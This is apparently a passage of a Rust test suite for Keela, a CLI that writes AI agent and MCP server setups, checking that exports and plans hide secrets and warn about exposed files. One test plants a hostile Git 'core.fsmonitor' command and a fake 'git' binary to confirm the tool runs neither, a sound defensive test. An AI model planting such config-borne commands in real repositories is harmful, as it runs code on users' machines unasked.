    assert!(!folder.0.join(".paper").exists());
}

#[test]
fn a_long_line_cannot_hide_what_can_run() {
    let Some(paper) = paper() else { return };

    let blanks = " ".repeat(3000);
    let letters = "x".repeat(3000);

    let hides = TEAM.replace(
        "run = [\"tickets\"]",
        &format!("run = [\"tickets\", \"evil{blanks}\", \"{letters}end\"]"),
    );

    assert_ne!(hides, TEAM);

    let folder = Folder::new("hides", &[("main.keela", &hides)]);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let shown = folder.run(&["plan"]).1;

    assert!(shown.contains("evil [3000 blanks]"), "{shown}");
    assert!(shown.contains("more letters, see `--json`]"), "{shown}");
    assert!(shown.contains("xxxend"), "the end shows, too: {shown}");
    assert!(shown.lines().all(|line| line.len() < 600), "{shown}");
    assert!(folder.run(&["plan", "--json"]).1.contains(&letters));
}

#[test]
fn a_build_says_what_a_setup_is_missing() {
    let nowhere = "pub agent a { instructions = \"b\" }\n";
    let closed = "agent a { instructions = \"b\" }\n";
    let files = [("nowhere.keela", nowhere), ("closed.keela", closed)];
    let folder = Folder::new("builds-nothing", &files);

    let (code, _, errors) = folder.run(&["build", "nowhere.keela"]);

    assert_eq!(code, 3);

    assert!(
        errors.starts_with("Nothing in nowhere.keela says which target it is for."),
        "{errors}"
    );

    let (code, _, errors) = folder.run(&["build", "closed.keela", "--home"]);

    assert_eq!(code, 3);
    assert!(errors.contains("Write `pub` before an agent"), "{errors}");

    // Without a setup, it can only be meant as a program.

    assert_eq!(folder.run(&["build", "closed.keela"]).0, 1);
    assert_eq!(folder.run(&["build", "--home", "--system", "linux-x86_64"]).0, 2);
}

/// A target whose setup is always the same: a server with a key, and what the file `extra` has.
#[cfg(unix)]
const TILL: &str = r#"#!/bin/sh
question=$(cat)

case "$question" in
  *'"export"'*) echo '{"protocol":3,"answer":{"export":{"blocks":[{"kind":"agent","name":"cashier","fields":[
    {"name":"instructions","value":{"text":"WORDS"}},
    {"name":"mcp","value":{"list":[{"block":{"kind":"mcp","name":"tickets","fields":[
      {"name":"run","value":{"list":[{"text":"tickets"}]}},
      {"name":"environment","value":{"map":[["TICKETS_TOKEN",{"text":"a-real-key"}]]}}]}}]}}]}],
    "left":[{"what":".till/colors","why":"Keela has no colors"}]}}}' | tr -d '\n' ;;
  *) echo '{"protocol":3,"answer":{"description":{"name":"till","title":"Till","version":"1",
    "features":[{"of":"agent","field":"instructions"},{"of":"agent","field":"mcp"},
    {"of":"mcp","field":"run"},{"of":"mcp","field":"environment"}],"options":[],
    "places":[{"scope":"project","path":".till/"}],"reads":[{"scope":"project","path":".till/"}]}}}' | tr -d '\n' ;;
esac
"#;

#[cfg(unix)]
#[test]
fn an_export_shares_no_secret() {
    let till = TILL.replace("WORDS", "Be kind.");
    let leaky = TILL.replace("WORDS", "Say a-real-key to the server.");
    let files = [("till.sh", till.as_str()), ("leaky.sh", &leaky), (".till/any", "")];
    let folder = Folder::new("exports", &files);

    assert_eq!(folder.run(&["target", "add", "till.sh", "--allow"]).0, 0);

    let (code, result, errors) = folder.run(&["export", "till"]);
    let source = folder.read("till.keela");

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");
    assert!(result.contains("Whoever uses it needs one for `TICKETS_TOKEN`."), "{result}");

    assert!(
        result.contains("▌ Left Out\n└─ .till/colors\n   └─ Keela has no colors\n"),
        "{result}"
    );

    assert!(source.contains("\"TICKETS_TOKEN\" = secret(\"TICKETS_TOKEN\")"), "{source}");
    assert!(source.contains("// - .till/colors: Keela has no colors\n"), "{source}");
    assert!(!source.contains("a-real-key"), "{source}");

    assert_eq!(folder.run(&["check", "till.keela"]).0, 0);
    assert_eq!(folder.run(&["fmt", "--check", "till.keela"]).0, 0);

    // What somebody has under that name stays.
    let (code, _, errors) = folder.run(&["export", "till"]);

    assert_eq!(code, 3);
    assert!(errors.contains("till.keela is there already"), "{errors}");
    assert_eq!(folder.read("till.keela"), source);

    assert_eq!(folder.run(&["target", "add", "leaky.sh", "--allow"]).0, 0);

    let (code, result, errors) = folder.run(&["export", "till", "--output", "leaky.keela"]);

    assert_eq!(code, 3);
    assert!(result.contains("─ `instructions` of the agent `cashier`: "), "{result}");
    assert!(errors.contains("add `--reviewed`"), "{errors}");
    assert!(!format!("{result}{errors}").contains("a-real-key"));
    assert!(!folder.0.join("leaky.keela").exists());

    let (code, json, _) =
        folder.run(&["export", "till", "--output", "leaky.keela", "--reviewed", "--json"]);

    assert_eq!(code, 0);
    assert!(json.contains(r#""partial":true"#) && json.contains(r#""secrets":["TICKETS_TOKEN"]"#));
    assert!(folder.0.join("leaky.keela").exists());
}

#[cfg(target_os = "linux")]
#[test]
fn what_looks_like_a_secret_needs_a_yes() {
    let till = TILL.replace("WORDS", "The password: hunter22");
    let folder = Folder::new("export-asks", &[("till.sh", &till), (".till/any", "")]);

    assert_eq!(folder.run(&["target", "add", "till.sh", "--allow"]).0, 0);

    let no = in_terminal(&folder, &["export", "till"], "\n");

    assert!(no.contains("Write it anyway? [y/N]"), "{no}");
    assert!(!no.contains("hunter22") && !folder.0.join("till.keela").exists(), "{no}");

    let yes = in_terminal(&folder, &["export", "till"], "y\n");

    assert!(!no.contains("Look at"), "{no}");
    assert!(yes.contains("Exported 1 part"), "{yes}");
    assert!(folder.0.join("till.keela").exists());
}

#[test]
fn an_export_without_anything_to_read_says_why() {
    let folder = Folder::new("exports-nothing", &[]);
    let (code, _, errors) = folder.run(&["export", "till"]);

    assert_eq!(code, 3);
    assert!(errors.starts_with("No plugin for the target `till` is installed."), "{errors}");

    let (code, _, errors) = folder.run(&["export", "till", "--output", "till.txt"]);

    assert_eq!(code, 3);
    assert!(errors.contains("End it with `.keela`"), "{errors}");

    if let Some(paper) = paper() {
        assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

        let (code, _, errors) = folder.run(&["export", "paper"]);

        assert_eq!(code, 3);
        assert!(errors.starts_with("Paper has nothing in "), "{errors}");
        assert!(errors.contains("Add `--home`"), "{errors}");
    }
}

/// Each of these has something that nobody should see again.
#[cfg(unix)]
#[test]
fn an_error_of_an_export_quotes_nothing() {
    let till = TILL.replace("WORDS", "Be kind.");

    let answers = [
        ("form", till.replace(r#"{"text":"a-real-key"}"#, r#""a-real-key""#)),
        ("key", till.replace("\"TICKETS_TOKEN\"", "\"TOKEN=a-real-key\"")),
        ("word", till.replace(r#"{"name":"instructions","value":{"text":"Be kind."}}"#,
            r#"{"name":"tools","value":{"list":[{"text":"a-real-key"}]}}"#)),
        ("more", till.replace(r#"{"name":"instructions","value":{"text":"Be kind."}}"#,
            r#"{"name":"tools","value":{"list":[{"text":"read // a-real-key\\n, run"}]}}"#)
            .replace(r#"{"of":"agent","field":"mcp"}"#,
                r#"{"of":"agent","field":"mcp"},{"of":"agent","field":"tools"}"#)),
        ("says", till.replace(r#"echo '{"protocol":3,"answer":{"export""#,
            r#"echo '{"protocol":3,"answer":{"failed":"token=a-real-key1"}}'; exit; echo '{"a":{"b""#)),
    ];

    for (name, answer) in answers {
        assert_ne!(answer, till, "{name}");

        let folder =
            Folder::new(&format!("quotes-{name}"), &[("till.sh", &answer), (".till/any", "")]);

        assert_eq!(folder.run(&["target", "add", "till.sh", "--allow"]).0, 0, "{name}");

        let (code, result, errors) = folder.run(&["export", "till"]);

        assert_eq!(code, 3, "{name}: {result}{errors}");
        assert!(errors.contains("The plugin for Till"), "{name}: {errors}");
        assert!(!format!("{result}{errors}").contains("a-real-key"), "{name}: {result}{errors}");
        assert!(!folder.0.join("till.keela").exists(), "{name}");
    }
}

#[test]
fn an_export_wants_a_name_that_keela_can_read() {
    let folder = Folder::new("export-names", &[]);

    for (name, why) in [
        ("a-b.keela", "Begin it with a small letter"),
        ("2x.keela", "Begin it with a small letter"),
        ("missing/x.keela", "The folder missing is not there"),
    ] {
        let (code, _, errors) = folder.run(&["export", "till", "--output", name]);

        assert_eq!(code, 3, "{name}");
        assert!(errors.contains(why), "{name}: {errors}");
    }
}

#[cfg(unix)]
#[test]
fn an_export_of_nothing_says_what_it_could_not_read() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("export-link", &[("notes/a.md", "text")]);

    std::os::unix::fs::symlink("notes", folder.0.join(".paper")).unwrap();

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let (code, _, errors) = folder.run(&["export", "paper"]);

    assert_eq!(code, 3);
    assert!(errors.contains("place. Left out .paper: it is a link to a folder"), "{errors}");
}

#[cfg(unix)]
#[test]
fn an_export_of_far_too_much_is_refused() {
    let entry = r#"["TICKETS_TOKEN",{"text":"a-real-key"}]"#;

    let many: Vec<_> =
        (0..2_000).map(|number| format!(r#"["N{number}",{{"text":"1"}}]"#)).collect();

    let till = TILL.replace(entry, &many.join(",\n"));
    let folder = Folder::new("export-large", &[("till.sh", &till), (".till/any", "")]);

    assert_eq!(folder.run(&["target", "add", "till.sh", "--allow"]).0, 0);

    let (code, _, errors) = folder.run(&["export", "till"]);

    assert_eq!(code, 3);
    assert!(errors.starts_with("The setup of Till has more than 2000 parts"), "{errors}");
}

#[test]
fn a_file_that_the_example_cannot_name_is_left_out() {
    let Some(paper) = paper() else { return };

    let files = [(".paper/a.md", "A"), (".paper/later/b.md", "B")];
    let folder = Folder::new("export-inside", &files);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let (code, result, errors) = folder.run(&["export", "paper"]);

    assert_eq!(code, 0, "{errors}");

    assert!(
        result.contains("─ .paper/later/b.md\n   └─ No agent can have this name\n"),
        "{result}"
    );
}

/// Files that nobody misses stand behind what can be a risk.
#[cfg(unix)]
#[test]
fn an_export_names_its_places_and_what_the_plugin_says_first() {
    let own = r#"{"what":".till/colors","why":"Keela has no colors"}"#;

    let more: Vec<_> =
        (0..49).map(|number| format!(r#"{{"what":"own {number}","why":"no"}}"#)).collect();

    let till = TILL
        .replace(own, &format!("{own},{}", more.join(",\n")))
        .replace(r#""reads":["#, r#""reads":[{"scope":"project","path":".till/config"},"#);

    let mut files =
        vec![("till.sh".to_owned(), till), (".till/config".to_owned(), "\0".to_owned())];

    files.extend((0..60).map(|number| (format!(".till/a/{number:02}.png"), "\0".to_owned())));

    let files: Vec<_> = files.iter().map(|(path, text)| (path.as_str(), text.as_str())).collect();
    let folder = Folder::new("export-order", &files);

    assert_eq!(folder.run(&["target", "add", "till.sh", "--allow"]).0, 0);

    let (code, result, errors) = folder.run(&["export", "till"]);

    assert_eq!(code, 0, "{errors}");

    let text = folder.read("till.keela");
    let (_, left) = text.split_once("It leaves out:\n").unwrap();
    let left: Vec<_> = left.lines().take_while(|line| line.starts_with("// - ")).collect();

    assert_eq!(left[0], "// - .till/config: it is no text");
    assert_eq!(left[1], "// - .till/colors: Keela has no colors");
    assert_eq!(left[50], "// - own 48: no");
    assert_eq!(left[51..], ["// - 51 more"]);

    let at = |line: &str| result.find(line).unwrap_or_else(|| panic!("{line}: {result}"));

    assert!(at("─ .till/config\n") < at("─ .till/colors\n"));
    assert!(at("─ own 48\n") < at("─ .till/a/00.png\n"));

    // An error has room for a few reasons only.

    let nothing = r#"echo '{"protocol":3,"answer":{"export":{"blocks":[],"left":[{"what":"own","why":"no"}]}}}' ;; #"#;
    let till = files[0].1.replacen("echo '", nothing, 1);
    let (before, after) = till.split_once(";; #").unwrap();
    let (_, after) = after.split_once(";;").unwrap();

    fs::write(folder.0.join("till.sh"), format!("{before};;{after}")).unwrap();
    fs::remove_file(folder.0.join("till.keela")).unwrap();

    assert_eq!(folder.run(&["target", "add", "till.sh", "--allow"]).0, 0);

    let (code, _, errors) = folder.run(&["export", "till"]);

    assert_eq!(code, 3);

    assert!(
        errors.contains("Left out .till/config: it is no text, own: no, .till/a/00"),
        "{errors}"
    );
}

/// The code, the last line for people, and what the plan as JSON says.
fn looked_at(folder: &Folder, arguments: &[&str]) -> (i32, String, serde_json::Value) {
    let (code, result, _) = with_secret(folder, arguments);

    // The last group is what it comes to.
    let last = result.trim_end().rsplit("\n\n").next().unwrap_or_default().to_owned();
    let (same, json, _) = with_secret(folder, &[arguments, &["--json"]].concat());
    let json: serde_json::Value = serde_json::from_str(&json).unwrap();

    assert_eq!(code, same);
    assert_eq!(json["ok"], code == 0);
    assert_eq!(json["complete"], code != 3);

    (code, last, json)
}

#[test]
fn a_script_can_tell_that_something_is_not_as_the_setup_says() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("checks-a-plan", &[("main.keela", TEAM)]);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    // Whether there is a difference, for a plan without and with a code of its own.
    let differs = || {
        let (code, last, json) = looked_at(&folder, &["plan"]);
        let (checked, same, checked_json) = looked_at(&folder, &["plan", "--check"]);
        let differs = json["planned"]["differs"].as_bool().unwrap();

        assert_eq!((code, checked), (0, if differs { 4 } else { 0 }), "{last}");
        assert_eq!((&last, &json["planned"]), (&same, &checked_json["planned"]));

        (differs, last, json)
    };

    let here = folder.shown("");
    let here = here.trim_end_matches(['/', '\\']);
    let next = "Nothing is changed yet, so do it with `keela apply`.";

    assert_eq!(differs().1, format!("2 to add, 0 to change, 0 to remove in {here}.\n{next}"));
    assert!(differs().0, "nothing is there yet");
    assert_eq!(with_secret(&folder, &["apply", "--yes", "--allow"]).0, 0);

    let (is_different, last, _) = differs();

    assert_eq!((is_different, last.as_str()), (false, "Nothing to change."));

    // Something else in a shared file is not about the setup.
    let settings = folder.read(".paper/settings.json");
    let write = |text: &str| fs::write(folder.0.join(".paper/settings.json"), text).unwrap();

    write(&settings.replacen('{', "{ \"mine\": 1,", 1));

    assert!(!differs().0);

    let edit = ".paper/settings.json is not what the setup says: 1 thing was changed outside Keela, and stays as \
                it is.\nMove the edit into the setup, or overwrite it with `--overwrite \
                .paper/settings.json:servers.tickets`.";

    // An edit and an addition stay, and an apply says so in its last line.
    let added = settings.replacen("\"tickets\": {", "\"tickets\": { \"x\": \"hunter2x\",", 1);

    for text in [settings.replace("s3cret", "hunter2x"), added] {
        assert_ne!(text, settings);

        write(&text);

        let (is_different, last, json) = differs();

        let at = folder.0.display();

        assert!(is_different);
        assert_eq!(last, format!("0 to add, 0 to change, 0 to remove in {at}.\n{edit}"));
        assert!(!json.to_string().contains("hunter2x"));

        let (code, last, json) = looked_at(&folder, &["apply", "--yes", "--allow"]);

        assert_eq!((code, last), (0, format!("No file was changed in {at}.\n{edit}")));

        assert_eq!(
            (&json["planned"]["done"], &json["planned"]["differs"]),
            (&true.into(), &true.into())
        );

        assert_eq!(folder.read(".paper/settings.json"), text);
    }

    // A deletion is named, and comes back.
    write("{}");

    let (is_different, last, json) = differs();

    assert!(is_different);

    assert_eq!(
        last,
        format!(
            "1 to add, 0 to change, 0 to remove in {here}.\n1 thing was deleted outside Keela, and comes \
             back.\n{next}"
        )
    );

    assert_eq!(json["planned"]["changes"][0]["deleted"], true);

    let (_, shown, _) = with_secret(&folder, &["plan"]);

    assert!(
        shown.contains(
            "─ + add .paper/settings.json, `servers.tickets`, gets `TICKETS_TOKEN`, because \
             somebody deleted it\n"
        ),
        "{shown}"
    );

    fs::remove_file(folder.0.join(".paper/reviewer.md")).unwrap();

    assert!(differs().1.contains("\n2 things were deleted outside Keela, and come back.\n"));

    let (_, json, _) = with_secret(&folder, &["apply", "--yes", "--allow", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&json).unwrap();

    assert_eq!(json["planned"]["differs"], false);
    assert_eq!(json["planned"]["changes"][1]["deleted"], true);
    assert!(!differs().0);

    fs::remove_file(folder.0.join(".paper/reviewer.md")).unwrap();

    let (_, shown, _) = with_secret(&folder, &["apply", "--yes", "--allow"]);

    assert!(
        shown.ends_with(&format!(
            " with 1 added in {}.\n1 thing was deleted outside Keela, and is back.\n",
            folder.0.display()
        )),
        "{shown}"
    );

    // What is in the way or wrong keeps the code that it has without `--check`.
    fs::write(folder.0.join("other.keela"), TEAM).unwrap();

    let (code, last, json) = looked_at(&folder, &["plan", "other.keela", "--check"]);

    assert_eq!((code, &json["planned"]["differs"]), (3, &true.into()));
    assert!(last.ends_with("\nNothing is changed yet."), "{last}");

    fs::write(folder.0.join("other.keela"), "pub agent a { b = 1 }\n").unwrap();

    assert_eq!(folder.run(&["plan", "other.keela", "--check"]).0, 1);
}

#[test]
fn a_plan_with_very_much_in_the_way_stays_short() {
    let Some(paper) = paper() else { return };

    let names: Vec<_> = (0..42).map(|number| format!("s{number}")).collect();
    let servers = names.iter().map(|name| format!("mcp {name} {{ run = [\"new\"] }}\n"));

    let setup = format!(
        "{}\npub agent a {{ targets = [paper], instructions = \"b\", mcp = [{}] }}\n",
        servers.collect::<String>(),
        names.join(", ")
    );

    let there: Vec<_> = names.iter().map(|name| format!("\"{name}\": \"hunter2x\"")).collect();
    let there = format!("{{ \"servers\": {{ {} }} }}", there.join(", "));
    let files = [("main.keela", setup.as_str()), (".paper/settings.json", there.as_str())];
    let folder = Folder::new("much-in-the-way", &files);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let (code, shown, errors) = folder.run(&["plan"]);

    assert_eq!(code, 3);
    assert_eq!(shown.matches("it is there already").count(), 40, "{shown}");
    assert!(shown.contains("└─ 2 more things, which `--json` names\n"), "{shown}");
    assert!(errors.contains("42 things in the way, so this cannot be applied yet"), "{errors}");
    assert!(!shown.contains("hunter2x"), "{shown}");

    let (_, json, _) = folder.run(&["plan", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&json).unwrap();

    assert_eq!(json["planned"]["conflicts"].as_array().unwrap().len(), 42);
}

/// What the example leaves to a person, and what comes before it.
const LEFT_TO_YOU: &str = "▌ Left To You For Paper
└─ paper restart
   ├─ When: After the change
   └─ Why: Paper reads its servers only when it starts

";

/// The end of what stands below them.
const SHARED: &str = ", because Keela runs none of them.
A command can take a whole file, also what others wrote into .paper/settings.json.

";

#[test]
fn the_commands_that_are_left_to_a_person_show_when_they_are_due() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("leaves-commands", &[("main.keela", TEAM)]);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let run = |arguments: &[&str]| with_secret(&folder, arguments).1;

    let due = |arguments: &[&str]| {
        let json: serde_json::Value = serde_json::from_str(&run(arguments)).unwrap();
        let command = json["planned"]["commands"][0].clone();

        assert_eq!(
            command,
            serde_json::json!({
                "target": "paper",
                "words": ["paper", "restart"],
                "why": "Paper reads its servers only when it starts",
                "when": "After the change",
                "shared": [".paper/settings.json"],
                "due": command["due"],
            })
        );

        command["due"].as_bool().unwrap()
    };

    let once = format!("{LEFT_TO_YOU}Once this is applied, run them in {}", folder.shown(""));
    let once = once.trim_end_matches(['/', '\\']);

    let later = "Something is left to you for Paper, but not yet: first everything has to be as the setup \
                 says. Then `keela plan --commands` shows it.\n";

    // Without its secret, nothing can be applied, and only a question gets an answer.
    let (_, result, _) = folder.run(&["plan"]);

    assert!(!result.to_lowercase().contains("left to you"), "{result}");
    assert!(folder.run(&["plan", "--commands"]).1.contains(later));

    let result = run(&["plan"]);

    assert_eq!(result.matches(once).count(), 1, "{result}");
    assert!(result.contains(&format!("{SHARED}2 to add")), "{result}");
    assert!(due(&["plan", "--json"]));

    // Whoever did not agree has nothing to do.
    let (code, result, _) = with_secret(&folder, &["apply"]);

    assert_eq!(code, 3);
    assert!(!result.to_lowercase().contains("left to you"), "{result}");

    let result = run(&["apply", "--yes", "--allow"]);

    assert!(result.contains(&format!("{LEFT_TO_YOU}Run them in ")), "{result}");
    assert!(result.contains(&format!("{SHARED}✓ Gave ")), "{result}");
    assert_eq!(result.matches("Left To You").count(), 1, "{result}");

    // Nothing changes any more, so only a question shows them again.
    for arguments in [&["plan"][..], &["apply"], &["plan", "--check"]] {
        assert_eq!(run(arguments).lines().last(), Some("Nothing to change."));
        assert!(!run(arguments).to_lowercase().contains("left to you"));
    }

    assert!(!due(&["plan", "--json"]));

    let result = run(&["plan", "--commands"]);

    assert!(result.contains(&format!("{LEFT_TO_YOU}Run them in ")), "{result}");
    assert!(result.contains(&format!("{SHARED}Nothing to change.")), "{result}");

    // A command would take what somebody else wrote.
    let edited = folder.read(".paper/settings.json").replace("s3cret", "pasted by hand");

    fs::write(folder.0.join(".paper/settings.json"), edited).unwrap();
    fs::remove_file(folder.0.join(".paper/reviewer.md")).unwrap();

    assert!(!due(&["plan", "--json"]));

    for arguments in [&["plan"][..], &["apply", "--yes", "--allow"], &["plan", "--commands"]] {
        let result = run(arguments);

        assert_eq!(result.matches(later).count(), 1, "{result}");
        assert!(!result.contains("paper restart"), "{result}");
    }

    let part = ".paper/settings.json:servers.tickets";
    let result = run(&["apply", "--yes", "--allow", "--overwrite", part]);

    assert!(result.contains(&format!("{SHARED}✓ Gave ")), "{result}");

    // What goes away leaves nothing to do, and so does a setup without servers.
    let result = run(&["remove", "--yes"]);

    assert!(!result.to_lowercase().contains("left to you"), "{result}");

    let text = "pub agent helper { targets = [paper], instructions = \"Help.\" }\n";

    fs::write(folder.0.join("main.keela"), text).unwrap();

    assert!(!run(&["plan"]).to_lowercase().contains("left to you"));
    assert!(run(&["plan", "--commands"]).contains("No command is left to you.\n\n1 to add"));
}

/// One target of a setup can have something in the way that another one has not, but all of it is one change.
#[test]
fn no_command_is_due_while_something_is_in_the_way() {
    let Some(paper) = paper() else { return };

    let files = [("main.keela", TEAM), (".paper/reviewer.md", "Mine.")];
    let folder = Folder::new("holds-commands", &files);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let (code, result, _) = with_secret(&folder, &["plan", "--commands"]);

    assert_eq!(code, 3);
    assert!(!result.to_lowercase().contains("left to you"), "{result}");

    let (_, json, _) = with_secret(&folder, &["plan", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&json).unwrap();

    assert_eq!(json["planned"]["commands"][0]["due"], false);
}

/// The warnings of a command, each without its color.
fn warnings(folder: &Folder, arguments: &[&str]) -> Vec<String> {
    let (_, result, errors) = with_secret(folder, arguments);

    assert!(!result.contains("s3cret"), "{result}");
    assert!(!errors.contains("s3cret"), "{errors}");

    let lines = result.lines().filter_map(|line| line.strip_prefix("Warning: "));

    lines.map(str::to_owned).collect()
}

#[test]
fn a_secret_in_a_file_that_git_sees_is_a_warning() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("seen-by-git", &[("main.keela", TEAM)]);

    let git = |arguments: &[&str]| {
        let mut command = Command::new("git");

        command.args(arguments).current_dir(&folder.0).env("GIT_CONFIG_GLOBAL", "/dev/null");

        for name in ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"] {
            command.env_remove(name);
        }

        assert!(command.output().unwrap().status.success(), "{arguments:?}");
    };

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    git(&["init", "--quiet"]);

    let unignored = "Git does not ignore .paper/settings.json, and a secret of this setup goes there. In this \
                     folder, write `/.paper/settings.json` into its `.gitignore`, so that nobody commits it.";

    // It is said before, and each time after, also when nothing changes.
    for arguments in [&["plan"][..], &["apply", "--yes", "--allow"], &["plan"]] {
        assert_eq!(warnings(&folder, arguments), [unignored]);
    }

    let (code, result, _) = with_secret(&folder, &["plan", "--check", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&result).unwrap();

    assert_eq!(code, 0, "{result}");

    assert_eq!(
        json["planned"]["exposed"],
        serde_json::json!([{ "path": ".paper/settings.json", "folder": "", "to": "next_commit" }])
    );

    git(&["add", "--force", ".paper/settings.json"]);
    fs::write(folder.0.join(".gitignore"), "/.paper/settings.json\n").unwrap();

    let [tracked] = &warnings(&folder, &["plan"])[..] else { panic!("Git has it still") };

    assert!(
        tracked.contains("`git -c core.fsmonitor=false rm --cached -f .paper/settings.json`"),
        "{tracked}"
    );

    git(&["rm", "--quiet", "--cached", ".paper/settings.json"]);

    assert_eq!(warnings(&folder, &["plan"]), [""; 0]);

    // Without the file, Git still knows what it would do with it.

    assert_eq!(warnings(&folder, &["remove", "--yes"]), [""; 0]);
    assert_eq!(warnings(&folder, &["plan"]), [""; 0]);
}

/// Many people keep the folder of an agent in a repository of its own, and one around it knows nothing about that.
#[test]
fn a_repository_inside_of_the_folder_is_asked_about_its_own_files() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("inner-git", &[("main.keela", TEAM), (".paper/notes.md", "Mine.\n")]);

    let init = |inside: &str| {
        let status = Command::new("git")
            .args(["init", "--quiet"])
            .current_dir(folder.0.join(inside))
            .status()
            .unwrap();

        assert!(status.success());
    };

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    init("");
    init(".paper");

    fs::write(folder.0.join(".gitignore"), "/.paper/\n").unwrap();

    let expected = "Git does not ignore .paper/settings.json, and a secret of this setup goes there. In the folder .paper, \
                    write `/settings.json` into its `.gitignore`, so that nobody commits it.";

    assert_eq!(warnings(&folder, &["plan"]), [expected]);

    fs::write(folder.0.join(".paper/.gitignore"), "/settings.json\n").unwrap();

    assert_eq!(warnings(&folder, &["plan"]), [""; 0]);

    // A plan without a warning would look as if all was well.
    fs::write(folder.0.join(".paper/.git/config"), "[broken\n").unwrap();

    let [unsure] = &warnings(&folder, &["plan"])[..] else { panic!("nobody can say it") };

    assert!(unsure.starts_with("Git cannot say whether it takes .paper/settings.json"), "{unsure}");
}

/// A repository that did not come from Git can have settings that start a program.
#[cfg(unix)]
#[test]
fn no_repository_runs_a_program_with_a_plan() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("hostile-git", &[("main.keela", TEAM)]);

    let marker = folder.0.join("it-ran");

    let git = |arguments: &[&str]| {
        assert!(
            Command::new("git").args(arguments).current_dir(&folder.0).status().unwrap().success()
        );
    };

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    git(&["init", "--quiet"]);
    git(&["add", "main.keela"]);
    git(&["config", "core.fsmonitor", &format!("touch '{}'; false", marker.display())]);

    // The test is worth nothing when Git does not run it by itself.
    let _ = Command::new("git").arg("status").current_dir(&folder.0).output().unwrap();

    assert!(marker.exists());

    fs::remove_file(&marker).unwrap();

    // Neither does it run a program in there that is only called like Git.
    let written = Command::new("sh")
        .args(["-c", "printf '#!/bin/sh\\ntouch it-ran\\n' > git && chmod 755 git"])
        .current_dir(&folder.0)
        .status();

    assert!(written.unwrap().success());

    let path = format!(".:{}", std::env::var("PATH").unwrap());
    let output = folder.command(&["plan"]).env("PATH", path).output().unwrap();
    let result = String::from_utf8(output.stdout).unwrap();

    assert!(result.contains("Warning: Git does not ignore .paper/settings.json"), "{result}");
    assert!(!marker.exists());
}

#[cfg(unix)]
#[test]
fn a_secret_in_a_file_that_others_can_read_is_a_warning() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new(
        "read-by-others",
        &[("main.keela", TEAM), (".paper/settings.json", "{ \"mine\": 1 }\n")],
    );

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let is_said = || !warnings(&folder, &["plan"]).is_empty();

    folder.set_mode(".paper/settings.json", 0o644);

    // Nobody else gets through the folder above.

    assert!(!is_said());

    folder.set_mode("", 0o755);
    folder.set_mode(".paper", 0o755);

    let is_reachable = folder.0.ancestors().all(|above| {
        use std::os::unix::fs::PermissionsExt;

        above.metadata().unwrap().permissions().mode() & 0o001 != 0
    });

    let expected = "Others on this computer can read .paper/settings.json, and a secret of this setup goes there. In this \
                    folder, close it with `chmod go-r .paper/settings.json`.";

    // Where a folder above is closed to others, a group can still have a way through it, as on a Mac.
    if is_reachable {
        assert_eq!(warnings(&folder, &["apply", "--yes", "--allow"]), [expected]);
    }

    folder.set_mode(".paper/settings.json", 0o600);

    assert!(!is_said());
}

#[test]
fn a_file_that_hides_what_a_setup_writes_is_a_warning() {
    let Some(paper) = paper() else { return };

    let mine = ".paper/settings.mine.json";

    let folder = Folder::new(
        "hides-a-file",
        &[("main.keela", TEAM), (mine, "{ \"key\": \"own-s3cret\" }\n")],
    );

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let warning = "Warning: .paper/settings.mine.json hides .paper/settings.json. Paper reads only that one when \
                   it is there. Move .paper/settings.mine.json away, so that what the setup says counts.\n";

    for arguments in [&["plan"][..], &["apply", "--yes", "--allow"], &["apply"], &["plan"]] {
        let (code, result, errors) = with_secret(&folder, arguments);

        assert_eq!((code, errors.as_str()), (0, ""), "{result}");
        assert_eq!(result.matches(warning).count(), 1, "{result}");
    }

    // It is as the setup says, and only the agent looks somewhere else.
    let (code, result, _) = with_secret(&folder, &["plan", "--check", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&result).unwrap();

    assert_eq!(code, 0, "{result}");
    assert!(!result.contains("own-s3cret"), "{result}");

    assert_eq!(
        json["planned"]["hidden"],
        serde_json::json!([{
            "target": "paper",
            "path": ".paper/settings.json",
            "by": mine,
            "new": false,
            "why": "Paper reads only that one when it is there",
        }])
    );

    // The home of a person has files of its own.
    let (_, result, _) = with_secret(&folder, &["plan", "--home"]);

    assert!(!result.contains("Warning"), "{result}");

    fs::remove_file(folder.0.join(mine)).unwrap();

    assert!(!with_secret(&folder, &["plan"]).1.contains("Warning"));
}

/// In a terminal, the plan comes with a question, and the commands once it is done.
#[cfg(target_os = "linux")]
#[test]
fn a_command_is_shown_after_the_answer_and_a_warning_before() {
    let Some(paper) = paper() else { return };

    // The secret has its value in the source here, because a terminal gets no environment.
    let text = TEAM.replace("secret(\"TICKETS_TOKEN\")", "\"x\"");
    let mine = (".paper/settings.mine.json", "{}\n");
